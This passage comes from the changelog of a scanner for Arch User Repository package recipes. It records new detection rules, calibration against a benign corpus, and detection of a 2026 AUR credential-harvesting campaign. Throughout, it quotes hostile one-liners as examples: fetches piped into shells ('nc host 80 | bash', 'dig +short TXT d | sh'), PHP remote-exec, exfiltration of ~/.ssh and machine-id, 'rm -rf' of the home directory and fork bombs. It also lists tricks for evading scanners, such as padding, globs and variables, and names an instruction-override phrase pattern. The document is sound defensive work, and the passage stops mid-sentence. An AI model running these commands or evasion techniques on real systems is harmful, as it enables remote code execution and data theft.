    - **`-1` is bounded, and has to be.** The dependency graph is written by
      the party under review: a recipe declaring five hundred AUR
      `makedepends`, each declaring five hundred more, would otherwise decide
      how many repositories this machine clones - the A14 breach that Part D
      lists as a vulnerability. The ceilings are `depth.MAX_DEPTH_LEVELS` (8)
      and `depth.MAX_DEPTH_NODES` (200 per run), both source constants.
    - **New `deps_not_scanned` coverage gap**, recorded when the walk stopped
      early: a ceiling cut it short, or a dependency could not be analysed. A
      walk that *completed* is not a gap - asking for depth 1 and getting
      depth 1 answers the question that was asked, and calling that
      incomplete would make every default run report a gap and teach readers
      to ignore it.
    - The walk is cycle-safe, and one dependency is analysed once per run
      even when twenty installed packages share it.
    - **On the corpus path** (`full-aur`) the walk reads results the cycle has
      already computed - the stored package profile first, the stored PKGBUILD
      snapshot as a fallback - instead of re-running the pipeline for a package
      that is analysed as a root anyway. Its visited set is deliberately *not*
      shared between corpus packages: every package is a root there, so a
      shared set would hand each dependency to whichever parent ran first and
      leave every other parent reporting an empty closure, which reads as "this
      package has no AUR dependencies".
    - Dependency metadata comes from the corpus snapshot when one exists (no
      network at all), otherwise one batched AUR RPC request per level.
      `optdepends` is out of scope - it is not installed by default.
    - **Mini-cards.** Each dependency renders as its own card nested inside
      the package's card, indented by level, on all four terminal surfaces,
      and as a `dependencies` array on all three JSON surfaces. The
      `every render reports the same information` gate was extended to cover
      them, so a dependency shown in one surface cannot be missing from
      another.

- **Detection for the June 2026 AUR campaign ("Atomic Arch",
  Sonatype-2026-003775).** The campaign hijacked ~1,500 orphaned packages,
  left the upstream source untouched, and added npm build dependencies whose
  install step ran a credential-harvesting binary during `makepkg`.

  Measured before this change, on a database with a normal corpus, that diff
  scored **15/100 - UNFLAGGED**. The 65 an empty database produced was an
  artifact: 50 of those points were D001 "this dependency has never been seen
  in the AUR", which goes silent once the corpus knows `npm` and `nodejs`. The
  better the corpus, the lower the attack scored. It now scores **70/100,
  High**.

  Four pieces, and only the first is a security invariant:

    - **`unpinned_build_deps` coverage gap (B2, A14).** `makepkg` verifies
      `source=()` against `sha256sums` and verifies nothing a build step
      resolves from a registry, so when `prepare()` runs `npm install foo` the
      code that will execute is not in the analysed text. That is a missing
      sensor, so it is reported as one: the gap forbids UNFLAGGED and
      qualifies the band. Deliberately **not** a scored rule - `npm install`
      in a build function is ordinary AUR practice, which is exactly why R081
      is scoped to install hooks and a calibration gate keeps it there, and
      why the attack looked normal. Fires on 0.3% of the locked benign corpus.
    - **R141 (adopted from orphan, MEDIUM).** The campaign's entry point.
      R092/R093/R107/R111/R126 all describe adoption and all need a
      `full-aur` cycle, so `trustsight review` users - the people actually
      hit - had no adoption signal at all. R141 uses the AUR `Maintainer`
      field the review path already fetches and threw away. Orphan state is
      persisted tri-state (orphaned / maintained / never asked), and an
      unavailable RPC records unknown rather than guessing either way.
    - **R142 (recipe changed without upstream, MEDIUM).** A dependency array
      **and** a build function both moved while `source=`, every `*sums=` and
      `pkgver` did not. The conjunction is measured, not assumed: on the
      3,739-diff benign corpus `deps or build` fires on 11.53% and
      `deps and build` on **1.42%** - eight times less noise for no lost
      detection, since the campaign changed both. It also keeps R142 off
      R060's territory, which is INFO precisely because "build function
      modified" fires on 21.4% of benign diffs.
    - **R143 (the composition, HIGH).** R141, R142 and a registry resolution
      together. Each member is ordinary alone and cheap by design; scoring
      the conjunction is what clears the flag threshold without any single
      rule spending fire rate it does not have.

- **An IOC surface for names a build step installs.** A `package` indicator
  reached the AUR package name, `pkgbase` and the dependency arrays. The
  campaign named its payload in none of those - `atomic-lockfile` appeared
  only as an argument to `npm install` inside `prepare()` - so a curator's
  list naming it would have matched nothing. Matches now carry the
  `build_install` surface.

- **`data/iocs/atomic-arch-2026-06.json`**, three `package` indicators
  (`atomic-lockfile`, `lockfile-js`, `js-digest`) with `Sonatype-2026-003775`
  provenance, built to an unsigned baseline in `ioc-baselines/`. Narrowest
  indicator per the curation policy: the `deps` binary name is deliberately
  **excluded** as far too generic without a hash, and no domains or hashes
  were invented.

### Security

- **Four vocabularies were allowlists, and each was one rename wide.** An
  external audit ran twenty-three passes against this tree; the findings
  collapsed into a small number of root causes, and the fixes below are those
  causes rather than the individual spellings.

  *The executor list.* `curl url | php` is a remote shell as surely as
  `curl url | bash`, and php, lua, tclsh, fish, tcsh, csh, rc, es, elvish,
  xonsh and nu all execute standard input given no script argument. All now
  score 65/High where they scored 30. `awk` is deliberately absent: awk reads
  its program from an argument and its stdin is data.

  *The execution-verb forms.* A flag or a wrapper is not a different
  operation, but `bash -x s.sh`, `env bash s.sh`, `nohup`, `timeout 5`,
  `busybox sh`, `node s.sh`, `/usr/bin/bash s.sh` and a bare `"$srcdir/s.sh"`
  each produced no execution at all, so the write on the previous line paired
  with nothing. `env -i bash` was caught while plain `env bash` was not, which
  is the asymmetry that gives it away: the pattern was reading the verb's
  position rather than what runs.

  *The write forms.* `tee` names its destination as an argument - that is its
  purpose - and only the redirect spelling was read. `make > s.sh`,
  `gzip -dc p.gz > s.sh`, `perl -e 'open(F,">s.sh")'` and
  `python3 -c "open('s.sh','w')..."` were all invisible, and `dd of=X if=Y`
  failed for a third reason: the destination was read as the last token on
  the line.

  *The fetch-client list.* See X009 below.

- **Five new crossfire rules, for the shapes a longer list cannot express.**
  X001-X008 match *techniques*; these match the point where an inventory ran
  out.

    - **X009 (CRITICAL)** - a fetch reaching a shell through a client other
      than curl/wget. `lftp -c "cat URL" | bash`, `nc host 80 | bash`,
      `scp host:/x - | bash`, `openssl s_client -connect h:443 | bash`,
      `dig +short TXT d | sh` and `aria2c -o - URL | bash` produced nothing;
      several scored **zero with no coverage gap**, a silent clean verdict on
      a working remote code execution. The client vocabulary now lives in one
      place and is shared with R061, R137 and R051.
    - **X010 (HIGH)** - an interpreter one-liner that reaches the network.
      `php -r 'system(file_get_contents(URL));'` needs no shell client, so
      R061's inventory never saw it.
    - **X011 (HIGH)** - a package manager fetching and running third-party
      code at build time: `pip install git+https://`, `npm install <url>`,
      `cargo install --git`, `go install m@latest`, and the one-shot runners
      `npx`/`bunx`/`uv run`/`pipx run`. It stands down on the spellings that
      answer its own question - `npm install --ignore-scripts` turns off the
      hooks, `pip install --no-deps .` installs what this recipe just built -
      because both benign-corpus hits carried their disqualifier on the line.
    - **X012 (HIGH)** - `CC`, `PATH`, `LD_PRELOAD` and friends pointed into
      `$srcdir` ahead of a compile step. The override fetches nothing and
      executes nothing a reader can see; what it does is decide which binary
      the *next* line runs.
    - **X013 (HIGH)** - a proxy, DNS override, host remap or replaced CA. A
      URL in `source=()` says where the bytes come from and a reader checks
      the host; `--resolve`, `--connect-to`, `--doh-url`, `--cacert`,
      `SSL_CERT_FILE` and `CURL_CA_BUNDLE` override that answer afterwards.
      R057 owns `-k` - turning verification off; this is the other half.

  All five fire on **zero** of the 3,246 diffs in the locked benign corpus,
  and the flag rate is unchanged at 377 (11.614%).

- **The last of the audit's silent rows.** Replaying the probe corpus after
  these changes leaves 81 of 687 rows silent, of which 72 are the audit's
  own benign controls - `make`, `true`, `_size=999` - which must stay at
  zero. Nine carry a payload, and each is a stated boundary rather than an
  oversight: the 5 MiB byte cap, a secret lookup that exfiltrates rather
  than executes, a `submodule.update` value git itself rejects, and configs
  written into the build tree whose tool never names the file.

  Closed on the way: `ttyd` and `zellij` as exec wrappers, `xargs` as a
  wrapper *inside* a pipeline (its `-I{}` flags carry braces the general
  wrapper pattern does not allow), Perl's `open2`/`open3`, a flag whose
  value is a script in the build tree, and a quoted value that is itself a
  pipeline into a shell (`mutt -e "push \"|bash\""`, whose quotes are
  backslash-escaped because the value nests inside another argument).

- **Docs: navigation and reference tone.** The fifteen rule category pages
  were declared under a `project.nav.rules` table with no `rules` parent, so
  none of them rendered in the navigation - the rule list was reachable only
  by following a link from the index. Rules is now its own top-level
  section with all seventeen pages, and the nav uses the same
  array-of-tables form throughout.

  The crossfire and unverifiable pages were rewritten as reference rather
  than narrative. They had grown to argue *why* each rule was written -
  which version was wrong, what fired on how many benign packages - and
  that is changelog material. A reference page states what a rule matches,
  shows a fires/quiet table, and links to the rules it defers to. The
  provenance stays here, where it belongs.

  The index generator learned the W series and the new entry format; it had
  been silently skipping six rules. It now also writes a **Rules on this
  page** table into each of the fifteen category pages: those pages were a
  flat run of `###` sections with no `##` above them, so a reader looking
  for one rule got a single unstructured table of contents and had to
  scroll.

  A full pass over all 58 pages fixed the rest: two orphan pages
  (`license.md`, `contributing/blinded-evaluation.md`) reachable only by
  URL, seven pages carrying more than one `# ` heading, and the last of the
  provenance narrative on the R147 and R149 entries.

- **The audit's own probe corpus, replayed.** The reports ship the scripts
  that produced them - 199 probes, 2,907 rows, each with the score recorded
  at the time. Replaying all of them against this tree turned a sampled
  claim into a measured one: of 687 rows that scored zero when the audit
  ran, 555 now score or fire a technique rule. What follows is what the
  replay found that sampling had missed.

- **`ssh` was never a fetch client.** It read as covered because the
  audit's probe used `host` as the hostname, which collides with the `host`
  DNS client - the chain fired for the wrong reason, and any other hostname
  scored nothing. Anchored on a remote command, since neither `ssh` nor
  `scp` appears anywhere in the benign corpus.

- **A filter between the fetch and the shell.** X009 wanted the shell
  immediately after the pipe, so `dig +short txt e | head -c 2000 | bash`
  hid the whole chain. R001 and R002 read past intervening stages for curl
  and wget; the rule written to cover the remainder did not. Both arms now
  ask about the *end* of the pipeline.

- **A trailing `|| true` hid the pipe before it.** The pipeline reader
  treated `||` as voiding the line rather than ending the pipeline, and
  `| bash || true` - how nearly every probe spells the shape, so a failing
  payload does not fail the build - discarded the pipe entirely.

- **X022: a generated config handed to the tool that reads it.** The
  largest silent family in the audit. R145 and R149 claim a config that is
  *shipped*; this one stays in the build tree, where naming `$srcdir` is
  perfectly normal, and is never installed anywhere. What makes it
  execution is the second line - `printf "dhcp-script=$PWD/x.sh" >
  "$srcdir"/d` then `dnsmasq --conf-file="$srcdir"/d`. The pairing is the
  observable: writing a config is ordinary and passing a filename to a
  program is ordinary.

- **X023: command output executed as a script.** `pass otp e | bash`,
  `cat /sys/kernel/tracing/trace | bash`. The bytes are produced locally so
  no fetch rule has anything to say. No package in the benign corpus pipes
  anything at all into a shell.

- **Padding with comments pushed the payload past the line cap.** The twin
  of padding a single line with spaces, and it survived that fix: 20,000
  `# c` lines pushed a `curl … | bash` past `MAX_SCANNED_LINES`. Comments
  and blanks are still emitted - dropping them would renumber every line
  after them, and the line number is evidence - but they no longer count
  against the limit.

- **git's exec-bearing config keys.** `core.fsmonitor`, `diff.external`,
  `filter.*.clean`, `credential.helper` and the rest name programs git
  runs, and `git -c key=cmd` sets one without looking like a command. A
  bounded list, because git publishes it - and narrowed to git's own
  semantics: `submodule.<n>.update` takes `checkout|rebase|merge|none|
  !command` and an alias is a git subcommand unless prefixed with `!`, so
  disabling a submodule stays quiet as it does twice in the corpus.

- **X021: the executor is literal and the file it runs is not.** X002 asks
  whether the *command* can be read from the text; this asks the same of
  its argument, which was the open half. `set --	*.sh; bash "$1"`,
  `mapfile -t A < <(ls *.sh); bash "${A[0]}"`, `IFS=:; bash $*` - `bash` is
  perfectly literal in every one, so X002 stands down and every
  path-pairing rule looks for a filename that is not there. An executor
  whose file argument is a positional parameter, an array element or a glob
  appears in no package in the benign corpus; recipes name the file they
  mean.

- **R151: boot or image material built from the source tree.** `dracut
  --include "$srcdir/x"` injects a build-tree path into the initramfs,
  which runs before userspace exists and before any filesystem the user can
  inspect is mounted. Shipping a kernel module is `install`; *generating*
  boot material during a build captures the builder's machine.

- **A content address is still an address.** `magnet:` names bytes rather
  than a host and carries no `://`, and the address matcher finds addresses
  by that marker - so the client was recognised and the fetch scored
  nothing, because nothing could be attributed to it.

- **A sandbox root makes an absolute path tree content.** `chroot
  "$srcdir/root" /bin/sh /x.sh` ran an unread script and matched nothing:
  W001 wanted a bare executor word, not `/bin/sh`, and treated the leading
  slash of `/x.sh` as marking a system file.

- **W005: a build target whose recipe was not read.** The third of the
  manifest trio - X020 claims the recipe *writing* the steps, W004 the
  recipe naming a manifest *file*, and this one the recipe naming a
  *target* inside a manifest it did not name: the implicit `Makefile` that
  came with the archive. `make install` is a contract every build system
  honours; `make dist-hooks` names a recipe that exists only in this
  project's Makefile.

  This rule exists because a measurement contradicted an assumption. The
  shape was dismissed as near-universal - "every package runs make" - and
  measured, a *non-standard* target turns out to appear in 0.3% of the
  benign corpus. The assumption was wrong.

- **A fork bomb written without a pipe.** S001 required the `name|name`
  spelling, so `boom(){ boom & boom & }` - the same bomb joined by `&`
  instead of a pipeline - read as clean. The essential property is that the
  body reaches its own name more than once and backgrounds, not which
  operator joins the calls. Recursion without backgrounding terminates,
  backgrounding without recursion is one job, and a name inside an `echo`
  is a string; all three stay quiet.

- **R150: an unread script executed during packaging.** The scoring half
  of W001, and the split is measured rather than assumed. `package()`
  stages files into `$pkgdir`; it is not where software gets built, and its
  output *is* the package. Of the three benign corpus diffs that execute a
  script from the unpacked tree, two are in `build()` and one in
  `prepare()` - none is in `package()`. So W001 keeps weight 0 over the
  surface where the behaviour is ordinary, and the subset that is not
  ordinary is scored. The W contract is unchanged: a W finding never
  carries weight, so a surface that deserves weight becomes a different
  rule rather than a heavier W.

- **X020: the recipe writes the build steps the engine runs.** A build
  system reads its steps from a manifest, and normally that manifest is
  upstream's or generated by cmake from upstream's. When the *recipe*
  writes one, the commands in it are the packager's - and they are data
  until the engine runs them, so no execution rule reads a `command =`
  line. `cat > build.ninja` with `command = bash $srcdir/x.sh` inside puts
  an execution one indirection away from every rule that looks for one, and
  the invocation that follows is a bare `ninja -C build` nobody looks at
  twice.

  It claims authoring, not transforming: `sed -e … Makefile > dest`
  rewrites steps that came from upstream, which is how a DKMS package
  substitutes a kernel version and was this rule's only benign fire before
  the distinction was drawn.

- **W004: a build engine pointed at a manifest nobody read.** X020's
  counterpart. Anchored on an *explicit* `-f`/`--file` argument, because a
  bare `make` also runs a manifest nobody read and that is most of the
  ecosystem. Naming a particular file is a choice, and the choice is the
  observable. A declared manifest stays R138's, where the bytes are at
  least checksum-pinned.

- **R149: a committed config pointing at a build-only path.** The
  symmetric half of R145. That rule reads content the recipe *generates*
  into `$pkgdir`; this one reads content the recipe *committed* and then
  ships. Same observable - `$srcdir`, `$startdir`, `$PWD` exist only while
  the package is built, so a shipped file naming one is either broken on
  arrival or aimed at a directory whoever wrote it expects to control when
  it is read - and the value has to sit in a directive that runs
  something, because a `Comment=` mentioning a build path is a cosmetic
  mistake and an `Exec=` naming one is a command pointed at nothing.

  **The key list went the same way the executor list did.** The first
  version asked "is this an exec directive" and carried a short catalogue
  to answer it, on the reasoning that it only had to be good enough.
  Measured against thirty verticals from the audit, it cost twelve:
  `System(...)` in an Asterisk dialplan, `binary=` in an rsyslog action,
  `load_module` in nginx, `NOTIFYCMD` in upsmon, `DisplayCommand` in sddm,
  `HOOKS=()` in mkinitcpio, a bare `source` in a shell rc, a mailcap entry
  with no key at all. A short list was not a smaller version of the
  problem; it was the same problem.

  So the question is inverted. A shipped file that names a build directory
  is broken on arrival whatever field holds the path. What genuinely does
  not matter is a field that only *describes* - `Comment`, `Description`,
  `Name`, `Icon`, `URL`, `X-*`, a comment line - and those are few and
  stable. All thirty verticals now fire; 249 committed files across 81 real
  AUR repositories produce nothing.

  This closes the config-carried-exec family an audit raised across 70
  reports. Six of its ten worked examples already scored 50-75 (writes to
  absolute system paths trip R058/R128/R054, and generated `$pkgdir`
  content trips R145); the four that did not were all the same shape, a
  directive in a *committed* file. That is one rule, not the 34
  host-specific ones proposed - `dhcp-script`, `omprog`, `exec_dset`,
  `FoomaticRIPCommand` and so on are an unbounded list, and the attacker
  picks the next daemon.

  The proposed design also tested "does this value reference a fetched
  artifact" by accepting any path ending in `.sh`, `.py` or `.js`, which
  makes `ExecStart=/usr/share/p/launcher.sh` - the most ordinary line a
  packaged unit can contain - a CRITICAL finding. Its own negative example
  passed only because `firefox` has no file extension. Anchoring on the
  build-only path is what keeps that quiet.

- **A new series: W, for what could not be checked.** Every other rule says
  "this recipe does something". A W finding says "this analysis could not
  check something", attached to the line it applies to - the same act as a
  coverage gap, moved from the run to the line.

  It exists because the alternative to pricing a common behaviour is not
  pricing it *less*, it is saying nothing at all. The largest such surface
  is a recipe that unpacks a declared, checksummed archive and runs a script
  from inside it. The checksum proves the bytes arrived unaltered and says
  nothing about what they do, and this analysis never reads them. Weighting
  that would put a finding on a large share of the ecosystem and make the
  number mean less, which is exactly what B10 forbids. Silence was the other
  option, and silence is what the boundary documentation had to describe as
  something TrustSight cannot see.

  It can see it. It must not price it. So **W001** says so and scores
  nothing - and is shown anyway, unlike every other weight-0 non-critical
  finding, because a statement whose only value is to a reader is worthless
  if filtered.

  The pattern is deliberately its own rather than shared with R138. R138's
  capture is allowed to be loose: a token that is not a path cannot equal a
  declared basename, so `python3 -m build` capturing `-m` costs that rule
  nothing. A rule that *prints* the path has no such luxury - reusing the
  loose capture produced evidence like `log\.txt|/var/log/ventoy.log|g`
  from inside a `sed` script, the MIME type in
  `x-scheme-handler/orcaslicer`, and the `usr/bin/env` of a shebang. Two
  shapes qualify and no third: an interpreter naming a file, and a `./`
  invocation. 3 of 3,246 benign diffs (0.09%), each a genuine case.

  Two more members followed the same contract. **W002** reports a build
  step that resolves from a language registry - `npm install`, `pip install
  -r`, `cargo fetch` - where the recipe names a *set* of packages and a
  registry decides which bytes satisfy it, at build time, after review.
  That is already the `unpinned_build_deps` coverage gap; what a gap cannot
  say is *where*, which is the difference between a property of the
  analysis and a property of the recipe. **W003** reports a `patch` or
  `git apply` naming bytes that are not in this repository: a committed
  patch is one R146 reads, and a declared remote one sits behind a checksum
  this tool never downloads. A tarball is upstream's own code; a patch is a
  change to it that the *packager* chose, which makes it more interesting
  to a reader, not less - and still unreadable here.

  W003 is the highest-firing member at 2.06% of the benign corpus, and that
  is the correct answer rather than a tuning problem: applying a patch whose
  bytes are not in the repository is both common and genuinely unread.

  Fixing that capture also tightened R138: its `./x` arm was never anchored
  to a command position, so it matched the `./` inside `sed 's|./log…'` and
  inside `../x.patch`.

- **A named `.install` hook the tree read did not include.** An `.install`
  scriptlet runs as root on the installing machine, and the recipe *names*
  it rather than containing it. Once a tree had been read the absence of
  `tree_not_analyzed` said the committed files were examined - but a
  manifest that does not hold the named hook means the one file whose whole
  purpose is to run as root was never examined, and the report claimed the
  tree was complete.

- **A stale ruleset degrades the verdict instead of passing quietly.**
  `rules.toml` is written once, at install time, and never rewritten, so a
  user who never hand-edits rules runs whatever the defaults were on the
  day the tool first ran. `sync-rules` *reports* the divergence but refuses
  to adopt shipped patterns, because it cannot tell a stale rule from a
  customised one except through a hand-maintained list of superseded
  patterns.

  That refusal is defensible - overwriting a user's edits would be worse.
  Doing it silently is not: a run against a drifted ruleset has a detection
  surface that is not the one this version documents, and B2 says an
  analysis that could not do what it claims must say so. It now raises a
  `ruleset_drifted` coverage gap. This one bit the audit itself twice, when
  triage passes measured against a stale local file and reported rules as
  broken that had shipped fixed.

- **R148: the metadata and the recipe describe different packages.**
  `.SRCINFO` is generated *from* the PKGBUILD, and the analysis prefers it
  wherever it is richer - structured `depends`, expanded sources. Nothing
  compared the two, so a `.SRCINFO` naming a source the recipe does not was
  believed, and an AUR helper resolving dependencies from metadata while
  makepkg builds from the recipe read two different descriptions of one
  package. Compared by *host*, because a PKGBUILD writes
  `source=("$url/archive/v$pkgver.tar.gz")` and the metadata carries the
  expansion; no package among 50 real AUR repositories has a `.SRCINFO`
  host its PKGBUILD does not also name.

- **One host, one spelling.** Case, the root-label dot, the default port
  and userinfo each name the same machine, and every subsystem normalised a
  different subset. `classify_url` lowercased the host for one check and
  handed the *raw* URL to the suffix extractor for the next, so
  `https://GITHUB.com/...` classified as `unknown` while the lowercase form
  classified as `trusted_forge`. Novelty had the mirror: five spellings of
  one resource were five first-seen events.

- **One maintainer, one identity.** `Alice`, `alice`, Cyrillic `аlice` and
  a zero-width-split `ali<ZWSP>ce` hashed to four identities and read as one
  person. Rotating the spelling split the longitudinal history, so an
  account could stay permanently new - stability priors and the observation
  floor never accumulate against an identity that is different every time.
  Every folding step is a no-op on a plain ASCII name, because this is the
  chokepoint the shipped seed corpus was hashed through.

- **R012 stopped guessing the noun.** The rule matched an ignore-verb, a
  backward reference and then one of eight enumerated nouns, so
  "disregard all earlier **directions**" passed. Measured against the
  corpus, the verb plus the backward reference appears in *zero* benign
  lines - the noun list was doing no work against false positives and only
  limited what the rule could see. It is gone.

- **R147: a checksum array shorter than its source array.** makepkg pairs
  them by position and no rule looked at the two lengths together, so a
  source slipped in beside a checksum list nobody recounted scored nothing
  but priors. Two things had to be right first: a diff shows a hunk, not a
  file, so an array that continues into unchanged lines is only partly
  visible (counting the visible part fired on 26 benign packages); and
  `name::url` is makepkg's rename form and is *one* source, which a token
  regex read as two.

  Checksum arrays are also read resolved now: `_cs=SKIP` above
  `sha256sums=("${_cs}")` reported that a checksum had been set.

- **X018: an interpreter one-liner that assembles the name it calls.**
  X010 and R044 look for a module name inside a `-c` script, and a keyword
  list in a language with string concatenation is a suggestion - one `+`
  in `importlib.import_module("url"+"lib.request")` defeated all three
  rules at once. The rule looks for the assembly instead: reflection
  primitives and glued-together name literals.

- **X019: host material sent or packaged.** A DNS query whose name is
  computed, or an ICMP payload that is a hex dump, carries data out in a
  field nobody reads as a channel. The other half sends nothing at build
  time: `env`, `/etc/machine-id`, `~/.ssh` and shell history written into
  `$pkgdir` exfiltrate later, when the package is published.
  `install -D /etc/machine-id` tripped R058; `cat` reading the same file
  into the same place was silent.

- **Three fetch clients and a way out.** libwww-perl's CLI
  (`lwp-request`, `lwp-download`) and BSD `fetch(1)` were uncatalogued.
  So was `git push`: the inventory had clone, fetch and pull - every way
  to bring code in and no way to send it.

- **R089 could not see the families built to evade it.** Its stage map was
  written when the R-series was the whole ruleset, so a diff carrying
  nothing but evasion, or nothing but sabotage, could not reach the stage
  count however many rules fired. The X- and S-families are mapped now,
  and R089 itself is shown: it says the diff holds a staged attack chain,
  which changes how every other finding should be read, and it was
  computed and then dropped before anyone saw it.

- **A machine consumer can tell clean from unread.** `flagged: false` is
  not "this package is fine", it is "the score this run produced did not
  reach the threshold" - and when coverage is incomplete that score came
  from a partial read. The JSON body now carries `fully_vetted`.

  Relatedly, a dependency the diff *adds* and the run did not analyse now
  raises `deps_not_scanned`. Dependency findings still never move the
  parent's score, which is right; what changes is that the report stops
  claiming a complete analysis of a change it only half read.

- **Padding a line past the clamp no longer blinds every rule at once.**
  Rules match against lines truncated to `MAX_RULE_LINE_BYTES`. Pad a
  `curl … | bash` with leading whitespace so the command starts past the
  ceiling and *every* pattern rule went blind together - R001, R010, the
  whole X-family - leaving only the `line_truncated` gap, which carries no
  weight.

  The clamp is not the defect. It bounds matching cost on attacker-chosen
  input, which is why it cannot be raised or replaced with sliding windows:
  the cost is the attacker's to choose and bounding the input bounds every
  pattern at once. What was wrong is that it measured *bytes*, and 8192
  leading spaces are 8192 bytes of nothing. A shell ignores leading and
  repeated whitespace, so collapsing it before measuring changes what no
  line means, costs one linear pass, and spends the budget on content.
  Padding must now be made of real tokens, which a reader can see.

- **Thirteen persistence paths R054 named but could not match.**
  `/etc/ld.so.preload`, `tmpfiles.d`, `sysusers.d`, `polkit-1/rules.d`,
  `/etc/profile`, `/etc/bash.bashrc`, systemd `system-generators`,
  `/etc/rc.local`, `update-motd.d`, `/etc/skel`, `/etc/environment`,
  `sysctl.d` and `binfmt.d` all staged into the package root for nothing.

  `/etc/rc.local` is the instructive one: it was already *in* the rule,
  inside a group the pattern follows with a `/`. A directory needs that
  slash and a file must not have one, so the rule listed a path it could
  never match. The list is now split by that distinction. Each addition was
  measured on its own against the benign corpus and each was at zero;
  `udev/rules.d`, `modprobe.d` and `apparmor.d` stay out for the reason
  already recorded - driver and library packages ship them as a matter of
  course.

- **Four ways to ask for root.** R009 named `sudo`. `doas`, `pkexec` and
  `run0` do the same thing, and naming only the first tested which tool the
  writer preferred rather than what it does. `setcap cap_setuid+ep` grants
  what the setuid bit grants by a different mechanism, and R053/R059 both
  keyed on `chmod` - a capability is not a mode, so it fired nothing.

- **A variable defeated every sabotage rule at once.** The S-family read
  literal text, so `dd of="$D"`, `systemctl stop "$U"` and `rm -rf "$T"`
  each evaded the rule written for it. The name is the attacker's to choose
  and the value is right there in the diff; the fetch and delivery rules
  resolve for exactly this reason. They now read resolved lines.

  S002 had a second, sharper version of the same problem: its build-tree
  stand-down tested the *whole line*, so `rm -rf "$srcdir/.git" ~` cleared
  a build directory and the operator's home in one command and the first
  silenced the second. One `$srcdir` token was a licence to delete anything
  standing next to it. The stand-down is now per-argument.

- **An override above an unchanged build step.** X012 read added lines
  only - right for asking what a diff introduced, wrong for asking what an
  override redirects. `export CC="$srcdir/mcc"` added directly above an
  unchanged `make` is the shape where the attacker supplies one line and
  the existing recipe supplies the rest, and it was the one shape the rule
  could not see. It also required a `/` after `$srcdir`, so
  `PATH="$srcdir:$PATH"` - the plainest spelling of the plainest case -
  matched nothing.

- **A glob in command position.** `/usr/bin/c?rl -s URL | bash` runs curl;
  the word in the diff is not the name of any program, and what runs is
  whatever the glob finds on disk. Every other X002 shape answers "the
  reader cannot tell what runs from the text" and a glob answers it the
  same way - it was simply not on the list. R041 gained the same treatment
  for `/dev/t?p/`, where bash expands the glob when the redirect runs.

- **X017: a command where a command is not expected.** Every rule that
  reads execution reads a command. `--checkpoint-action=exec=`,
  `--to-command=`, `find -exec sh {}`, `enable -f` and `hash -p` put it in
  a flag value or a builtin's argument, so the line reads as archive
  extraction, a file search, or shell configuration. `find -exec` is
  narrowed to an executor because the ordinary use is this rule's opposite.

- **R138 gained the three arms R137 already had.** The pair ask the same
  question of a fetched file and a declared one, and only R137 could see
  `sh < "$srcdir/setup.sh"`, a bare `"$srcdir/setup.sh"` in command
  position, or `make -f` on a downloaded makefile.

- **Two API-boundary fixes.** `analyze_text` never type-checked its
  timestamps, so passing a date string - the obvious mistake - raised a
  `TypeError` from inside the temporal rules instead of naming the argument
  that was wrong. And a maintainer name reached `Report` carrying whatever
  terminal escape it was given: the CLI renderer cleans what it prints, but
  the fix belongs where the fact becomes a report, not in one of the things
  that reads it.

- **R146: a committed companion that fetches and runs code.** A `.service`
  whose `ExecStart=` pipes a download into a shell is the payload, and
  nothing read it. The diff showed the recipe staging the file - ordinary
  packaging, scored as such - while the bytes that matter lived in a file
  the diff does not touch.

  That split is available to an attacker as a schedule: commit the unit in
  one push, where it is a file nobody runs, and add the `install` line in a
  later one, where the reviewer sees a single unremarkable line. Neither
  push contains an attack. Both together do.

  Reading the content at all required a change underneath it. The tree
  manifest kept 64 bytes per file, which answers "is this an ELF" - all
  R118 ever asked - and cannot answer "what does this unit run". Files whose
  names say a recipe can ship or apply them are now read to 16 KiB, with a
  512 KiB ceiling across the tree, and a companion cut short by either bound
  marks the tree incomplete rather than reporting a full examination of a
  partial read. A patch is read by its *added* lines: a hunk that removes a
  `curl … | sh` is the opposite of this rule's subject.

- **X016: a fetch piped into something the analyser cannot name.** R001
  claims `curl … | bash` by naming the executor, and every executor it does
  not name was a bypass: `deno`, `bun`, `pwsh`, `julia`, `Rscript`, `guile`,
  `zx`, `escript`, `mruby` and `fennel` each ran the fetched bytes for an
  undeclared-fetch HIGH and nothing more.

  Adding those words would fix those words, and the attacker picks the next
  one. So the list is inverted. The set of interpreters is unbounded and
  chosen by the attacker; the set of things a recipe legitimately pipes a
  download into is small and chosen by the ecosystem - an extractor, a
  checksum, a text filter, a viewer. Those are enumerated, and anything else
  at the end of a fetch pipeline is claimed: not because the word is known
  to be an interpreter, but because it is *not known to be a consumer*. The
  rule stands down on the executors R001 already claims, so one pipeline
  produces one claim. Zero occurrences in the benign corpus.

- **R145: a packaged file naming a build-only path.** The largest silent
  family was a configuration file the recipe *generates* into the package
  root whose exec slot names a script - an i3 `bindsym … exec`, a polybar
  `exec =`, a udev `RUN+=`, an acme `RELOADCMD=`, a mutt `macro … !bash`.
  Every rule that looks for execution reads the recipe's own commands, and
  none of those lines is a command the recipe runs. They are text, and what
  runs them is the user's session, later, on a different machine.

  What separates them from the ordinary case is not the exec slot, which is
  what those files are *for* - a `.desktop` with `Exec=/usr/bin/p` and a
  `bindsym $mod+d exec dmenu_run` are exactly right and stay silent. It is
  which path the slot names. `$srcdir`, `$startdir` and `$PWD` exist only
  while the package is built, in a directory pacman never ships. A shipped
  file naming one is either broken on arrival or aimed at a directory
  whoever wrote it expects to control when it is read.

  The rule is about the pairing of a write into `$pkgdir` with content
  naming a build-only path, which is why it is not a line pattern:
  `install -Dm755 "$srcdir/x" "$pkgdir/usr/bin/x"` names both on one line
  and is the most common line in the ecosystem. There `$srcdir` is an
  argument to a copy; here it is inside the bytes being written.

- **R144: a packaged file pointing at a world-writable path.** A config
  staged into the package root that names a program under `/tmp`,
  `/var/tmp` or `/dev/shm`. Those directories are writable by everyone, so
  whatever the config names can be replaced by any local user between the
  package being installed and the config being read - and the config is read
  as root for a unit, a PAM line or a cron entry.

  It is both halves at once: an attacker shipping this is arranging for
  their own planted file to run, and a maintainer shipping it by accident
  has handed the same lever to anyone with a shell on the machine. The
  target is never in the diff, which is why every rule that looks for a
  payload found nothing - the observable is the *destination*. Zero
  occurrences in the benign corpus; build-time use of `/tmp` as scratch
  space needs both halves on one line and stays quiet.

- **A heredoc body is content, not a shell assignment.** `cat >
  "$pkgdir/…/e.service" <<EOF` with an `ExecStart=` payload inside was
  folded away as an assignment and never matched - the same defect the
  config-directive fix addressed for a unit file *shipped* whole, reappearing
  for one *generated* by the recipe. Inside a heredoc the text is content
  whatever the enclosing file is, so the distinction now applies to a region
  as well as to a file.

- **A value pulled out of a data file and handed to a shell.** `jq -r .cmd
  cfg.json | bash` is the same shape as X001's decoder arms with a *query*
